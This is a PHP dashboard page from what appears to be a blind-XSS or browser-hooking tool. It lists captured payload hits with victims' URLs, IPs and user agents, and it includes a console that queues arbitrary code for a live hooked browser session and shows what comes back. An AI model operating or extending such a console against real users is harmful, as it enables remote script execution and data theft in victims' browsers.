<?php
declare(strict_types=1);
require_once __DIR__ . '/lib/auth.php';
require_once __DIR__ . '/lib/layout.php';
require_once __DIR__ . '/lib/report_access.php';
require_once __DIR__ . '/lib/session-queue.php';
boot();

$user = require_login();

if (($_SERVER['REQUEST_METHOD'] ?? 'GET') === 'POST') {
    csrf_check();
    if (($_POST['action'] ?? '') === 'session_push') {
        $sessionId = (string) ($_POST['session'] ?? '');
        $back = 'Location: sessions.php' . ($sessionId !== '' ? '?session=' . rawurlencode($sessionId) : '');
        $pushBid = preg_replace('/[^a-z0-9_-]/i', '', substr((string) ($_POST['bid'] ?? ''), 0, 32));
        $pushPid = preg_replace('/[^a-z0-9_-]/i', '', substr((string) ($_POST['pid'] ?? ''), 0, 32));
        $pushCode = substr(trim((string) ($_POST['code'] ?? '')), 0, 10000);
        // Otorisasi mengikuti sesi target (bid), bukan pid yang dikirim user:
        // cari laporan yang memiliki bid tersebut lalu cek kepemilikannya.
        $targetReport = null;
        if ($pushBid !== '') {
            foreach (reports_store()->all() as $candReport) {
                if ((string) ($candReport['bid'] ?? '') === $pushBid) {
                    $targetReport = $candReport;
                    break;
                }
            }
        }
        $canPush = is_admin($user) || ($targetReport !== null && report_can_manage($targetReport, $user));
        if (!$canPush) {
            flash(t('payloads.forbidden'), 'err');
            header($back);
            exit;
        }
        if ($targetReport !== null) {
            $pushPid = (string) ($targetReport['pid'] ?? $pushPid);
        }
        if ($pushBid === '') {
            flash(t('sessions.console_no_bid'), 'err');
            header($back);
            exit;
        }
        if ($pushCode === '') {
            flash(t('sessions.console_empty_code'), 'err');
            header($back);
            exit;
        }
        session_queue_push($pushBid, $pushPid, $pushCode);
        flash(t('sessions.console_queued'));
        header($back);
        exit;
    }
}

$reports = reports_store()->all();
if (!is_admin($user)) {
    $reports = array_filter($reports, static fn (array $r): bool => report_can_manage($r, $user));
}
uasort($reports, static fn (array $a, array $b): int => (string) ($a['at'] ?? '') <=> (string) ($b['at'] ?? ''));

$q = trim((string) ($_GET['q'] ?? ''));
$selectedId = (string) ($_GET['session'] ?? '');
$pstore = payloads_store();
$payloadBySlug = [];
foreach ($pstore->all() as $p) {
    $payloadBySlug[(string) ($p['slug'] ?? '')] = $p;
}

if ($q !== '') {
    $needle = mb_strtolower($q);
    $reports = array_values(array_filter($reports, static function (array $r) use ($needle, $payloadBySlug): bool {
        $p = $payloadBySlug[(string) ($r['pid'] ?? '')] ?? null;
        $hay = mb_strtolower((string) (
            ($r['url'] ?? '') . ' ' .
            ($r['origin'] ?? '') . ' ' .
            ($r['ip'] ?? '') . ' ' .
            ($r['ua'] ?? '') . ' ' .
            ($r['title'] ?? '') . ' ' .
            ($r['referer'] ?? '') . ' ' .
            ($p['name'] ?? '') . ' ' .
            ($p['slug'] ?? '')
        ));
        return mb_stripos($hay, $needle) !== false;
    }));
}

$groups = [];
foreach ($reports as $r) {
    $ts = strtotime((string) ($r['at'] ?? ''));
    if ($ts === false) {
        $ts = (int) ($r['created_at'] ?? time());
    }
    $base = (string) ($r['ip'] ?? '-') . '|' . (string) ($r['ua'] ?? '-') . '|' . (string) ($r['pid'] ?? '-');
    if (!isset($groups[$base])) {
        $groups[$base] = ['key' => $base, 'reports' => [], 'last' => 0];
    }
    $group = &$groups[$base];
    if ($group['last'] !== 0 && $ts - $group['last'] > 1800) {
        $base = $base . '#' . $ts;
        $groups[$base] = ['key' => $base, 'reports' => [], 'last' => 0];
        $group = &$groups[$base];
    }
    $group['reports'][] = $r;
    $group['last'] = $ts;
    unset($group);
}

foreach ($groups as &$group) {
    $group['id'] = substr(sha1((string) $group['key']), 0, 12);
    usort($group['reports'], static fn (array $a, array $b): int => (string) ($a['at'] ?? '') <=> (string) ($b['at'] ?? ''));
    $group['first'] = strtotime((string) ($group['reports'][0]['at'] ?? ''));
    if ($group['first'] === false) {
        $group['first'] = (int) ($group['reports'][0]['created_at'] ?? time());
    }
    $group['last'] = strtotime((string) ($group['reports'][count($group['reports']) - 1]['at'] ?? ''));
    if ($group['last'] === false) {
        $group['last'] = (int) ($group['reports'][count($group['reports']) - 1]['created_at'] ?? time());
    }
    $group['payload'] = $payloadBySlug[(string) ($group['reports'][0]['pid'] ?? '')] ?? null;
    $group['hosts'] = array_values(array_unique(array_map(static function (array $r): string {
        return (string) (parse_url((string) ($r['url'] ?? ''), PHP_URL_HOST) ?: '-');
    }, $group['reports'])));
    $group['spider'] = false;
    $group['persistent'] = false;
    foreach ($group['reports'] as $r) {
        if (!empty($r['spider'])) $group['spider'] = true;
        if (!empty($r['persistent'])) $group['persistent'] = true;
    }
    $group['latest'] = $group['reports'][count($group['reports']) - 1];
}
unset($group);

uasort($groups, static fn (array $a, array $b): int => $b['first'] <=> $a['first']);

$selected = null;
if ($selectedId !== '') {
    foreach ($groups as $group) {
        if (($group['id'] ?? '') === $selectedId) {
            $selected = $group;
            break;
        }
    }
}

function session_time(int $ts): string
{
    return date('d M Y H:i:s', $ts);
}

function session_duration(int $start, int $end): string
{
    $s = max(0, $end - $start);
    if ($s < 60) return $s . ' dtk';
    if ($s < 3600) return floor($s / 60) . ' mnt';
    if ($s < 86400) return floor($s / 3600) . ' jam';
    return floor($s / 86400) . ' hari';
}

$payloadLabel = static function (?array $p): string {
    if ($p === null) return '-';
    $name = trim((string) ($p['name'] ?? ''));
    return $name !== '' ? $name : '-';
};

layout_header(t('sessions.title'), $user, false, 'assets/racoon-icon.png', '', ['assets/dashboard-reports-v4.css', 'assets/sessions.css?v=2']);

if ($f = take_flash()) {
    echo '<div class="alert ' . e($f['type']) . '">' . e($f['msg']) . '</div>';
}
?>
<div class="page-head">
  <div>
    <p class="muted small"><?= e(t('sessions.subtitle')) ?></p>
  </div>
  <div class="actions">
    <a class="btn ghost small" href="payloads.php"><?= e(t('sessions.create_payload')) ?></a>
  </div>
</div>

<?php if ($selected !== null): ?>
  <div class="card">
    <div class="session-head">
      <div>
        <a class="small" href="sessions.php"><?= e(t('sessions.back')) ?></a>
        <h2 style="margin:6px 0 2px"><?= e($payloadLabel($selected['payload'])) ?></h2>
        <p class="muted small" style="margin:0">
          <?= e(t('sessions.session_id')) ?>: <code><?= e($selected['id']) ?></code> ·
          <?= e(t('sessions.hits', ['count' => count($selected['reports'])])) ?>
        </p>
      </div>
      <?php if (!empty($selected['latest'])): ?>
        <a class="btn small" href="<?= e(report_url($selected['latest'])) ?>"><?= e(t('sessions.latest')) ?> →</a>
      <?php endif; ?>
    </div>
    <div class="session-meta">
      <span><?= e(t('sessions.start')) ?>: <?= e(session_time($selected['first'])) ?></span>
      <span><?= e(t('sessions.last')) ?>: <?= e(session_time($selected['last'])) ?></span>
      <span><?= e(t('sessions.duration')) ?>: <?= e(session_duration($selected['first'], $selected['last'])) ?></span>
      <span><?= e(t('sessions.ip')) ?>: <code><?= e((string) ($selected['reports'][0]['ip'] ?? '-')) ?></code></span>
      <span class="session-ua"><?= e(t('sessions.ua')) ?>: <?= e(mb_strimwidth((string) ($selected['reports'][0]['ua'] ?? '-'), 0, 120, '…')) ?></span>
    </div>
    <?php if ($selected['spider'] || $selected['persistent']): ?>
      <div class="badge-row" style="margin-top:10px">
        <?php if ($selected['spider']): ?><span class="pill"><?= e(t('sessions.spider')) ?></span><?php endif; ?>
        <?php if ($selected['persistent']): ?><span class="pill"><?= e(t('sessions.persistent')) ?></span><?php endif; ?>
      </div>
    <?php endif; ?>
  </div>

  <?php $sessionBid = (string) ($selected['latest']['bid'] ?? ''); ?>
  <?php if ($sessionBid !== ''): ?>
  <?php $queue = session_queue_read($sessionBid); $isLive = !empty($queue['last_seen']) && time() - (int) $queue['last_seen'] < 35; ?>
  <?php $canPush = is_admin($user) || report_can_manage((array) ($selected['latest'] ?? []), $user); ?>
  <section class="card session-console">
    <div class="card-head">
      <h2><?= e(t('sessions.console_title')) ?></h2>
      <span class="pill"><?= $isLive ? e(t('sessions.console_live')) : e(t('sessions.console_offline')) ?></span>
    </div>
    <p class="muted small" style="margin:0 0 12px"><?= e(sprintf(t('sessions.console_desc'), $sessionBid)) ?></p>
    <?php if ($canPush): ?>
    <form method="post" class="session-console-form">
      <input type="hidden" name="csrf" value="<?= e(csrf_token()) ?>">
      <input type="hidden" name="action" value="session_push">
      <input type="hidden" name="session" value="<?= e((string) $selected['id']) ?>">
      <input type="hidden" name="bid" value="<?= e($sessionBid) ?>">
      <input type="hidden" name="pid" value="<?= e((string) ($selected['payload']['slug'] ?? '')) ?>">
      <textarea name="code" rows="3" required spellcheck="false" placeholder="<?= e(t('sessions.console_placeholder')) ?>"></textarea>
      <button class="btn small" type="submit"><?= e(t('sessions.console_send')) ?></button>
    </form>
    <?php else: ?>
    <p class="muted small"><?= e(t('sessions.console_view_only')) ?></p>
    <?php endif; ?>
    <?php if (!empty($queue['commands'])): ?>
      <p class="muted small"><?= e(sprintf(t('sessions.console_pending'), count($queue['commands']))) ?></p>
    <?php endif; ?>
    <?php if (empty($queue['results'])): ?>
      <p class="muted small"><?= e(t('sessions.console_empty')) ?></p>
    <?php else: ?>
      <div class="console-log">
      <?php foreach (array_reverse($queue['results']) as $res): ?>
        <div class="console-row">
          <span class="muted small nowrap"><?= e(date('H:i:s', (int) ($res['ts'] ?? time()))) ?></span>
          <pre><?= e((string) ($res['result'] ?? '')) ?></pre>
        </div>
      <?php endforeach; ?>
      </div>
    <?php endif; ?>
  </section>
  <?php endif; ?>

  <div class="card">
    <div class="card-head"><h2><?= e(t('sessions.hits', ['count' => count($selected['reports'])])) ?></h2><span class="muted small"><?= e(t('sessions.session_id')) ?>: <?= e($selected['id']) ?></span></div>
    <?php if (!$selected['reports']): ?>
      <p class="muted"><?= e(t('sessions.no_hits')) ?></p>
    <?php else: ?>
      <div class="ez-reports-wrap">
        <table class="tbl ez-reports">
          <thead>
            <tr>
              <th><?= e(t('sessions.report_time')) ?></th>
              <th><?= e(t('sessions.report_page')) ?></th>
              <th><?= e(t('sessions.report_payload')) ?></th>
              <th><?= e(t('sessions.report_title')) ?></th>
              <th><?= e(t('sessions.report_ip')) ?></th>
              <th class="right"><?= e(t('sessions.open_report')) ?></th>
            </tr>
          </thead>
          <tbody>
          <?php foreach ($selected['reports'] as $r):
              $host = parse_url((string) ($r['url'] ?? ''), PHP_URL_HOST) ?: '-';
              $path = parse_url((string) ($r['url'] ?? ''), PHP_URL_PATH) ?: '/';
          ?>
            <tr>
              <td class="nowrap muted small"><?= e(session_time((int) strtotime((string) ($r['at'] ?? '')) ?: time())) ?></td>
              <td class="ez-path" title="<?= e($r['url'] ?? '') ?>">
                <span class="ez-host"><?= e($host) ?></span> <?= e(mb_strimwidth($path, 0, 80, '…')) ?>
              </td>
              <td><span class="pill"><?= e($payloadLabel($payloadBySlug[(string) ($r['pid'] ?? '')] ?? null)) ?></span></td>
              <td class="muted small"><?= e(mb_strimwidth((string) ($r['title'] ?? '-'), 0, 90, '…')) ?></td>
              <td class="mono small muted"><?= e((string) ($r['ip'] ?? '-')) ?></td>
              <td class="right ez-actions">
                <a class="icon-btn" href="<?= e(report_url($r)) ?>" title="<?= e(t('sessions.open_report')) ?>" aria-label="<?= e(t('sessions.open_report')) ?>">→</a>
              </td>
            </tr>
          <?php endforeach; ?>
          </tbody>
        </table>
      </div>
    <?php endif; ?>
  </div>
<?php else: ?>
  <form class="dash-search" method="get" action="sessions.php" role="search">
    <input class="input" type="search" name="q" value="<?= e($q) ?>" placeholder="<?= e(t('sessions.search')) ?>" aria-label="<?= e(t('sessions.search')) ?>">
    <button class="btn small" type="submit"><?= e(t('sessions.apply')) ?></button>
    <?php if ($q !== ''): ?><a class="btn ghost small" href="sessions.php"><?= e(t('sessions.reset')) ?></a><?php endif; ?>
  </form>

  <div class="dash-toolbar">
    <span class="muted small">
      <?= e(t('sessions.count', ['count' => count($groups)])) ?>
      <?php if ($q !== ''): ?>· <?= e(t('sessions.search')) ?>: “<?= e($q) ?>”<?php endif; ?>
    </span>
  </div>

  <?php if (!$groups): ?>
    <div class="empty">
      <div class="empty-icon">🧾</div>
      <div class="strong"><?= e(t('sessions.empty')) ?></div>
      <p class="muted small"><?= e(t('sessions.empty_text')) ?></p>
      <a class="btn small" href="payloads.php"><?= e(t('sessions.create_payload')) ?></a>
    </div>
  <?php else: ?>
    <div class="session-list">
      <?php foreach (array_slice($groups, 0, 200) as $group): ?>
        <div class="session-card">
          <div class="session-head">
            <div>
              <span class="pill">#<?= e($group['id']) ?></span>
              <div class="strong" style="margin-top:6px"><?= e($payloadLabel($group['payload'])) ?></div>
              <div class="muted small">
                <?= e((string) ($group['reports'][0]['ip'] ?? '-')) ?> ·
                <?= e(mb_strimwidth((string) ($group['reports'][0]['ua'] ?? '-'), 0, 100, '…')) ?>
              </div>
            </div>
            <a class="btn ghost small" href="sessions.php?session=<?= e($group['id']) ?>"><?= e(t('sessions.detail')) ?></a>
          </div>
          <div class="session-meta">
            <span><?= e(t('sessions.hits', ['count' => count($group['reports'])])) ?></span>
            <span><?= e(t('sessions.start')) ?>: <?= e(session_time($group['first'])) ?></span>
            <span><?= e(t('sessions.last')) ?>: <?= e(session_time($group['last'])) ?></span>
            <span><?= e(t('sessions.hosts')) ?>: <?= e(implode(', ', array_slice($group['hosts'], 0, 6))) . (count($group['hosts']) > 6 ? ' …' : '') ?></span>
          </div>
          <?php if ($group['spider'] || $group['persistent']): ?>
            <div class="badge-row" style="margin-top:8px">
              <?php if ($group['spider']): ?><span class="pill"><?= e(t('sessions.spider')) ?></span><?php endif; ?>
              <?php if ($group['persistent']): ?><span class="pill"><?= e(t('sessions.persistent')) ?></span><?php endif; ?>
            </div>
          <?php endif; ?>
        </div>
      <?php endforeach; ?>
    </div>
  <?php endif; ?>
<?php endif; ?>

<?php layout_footer(); ?>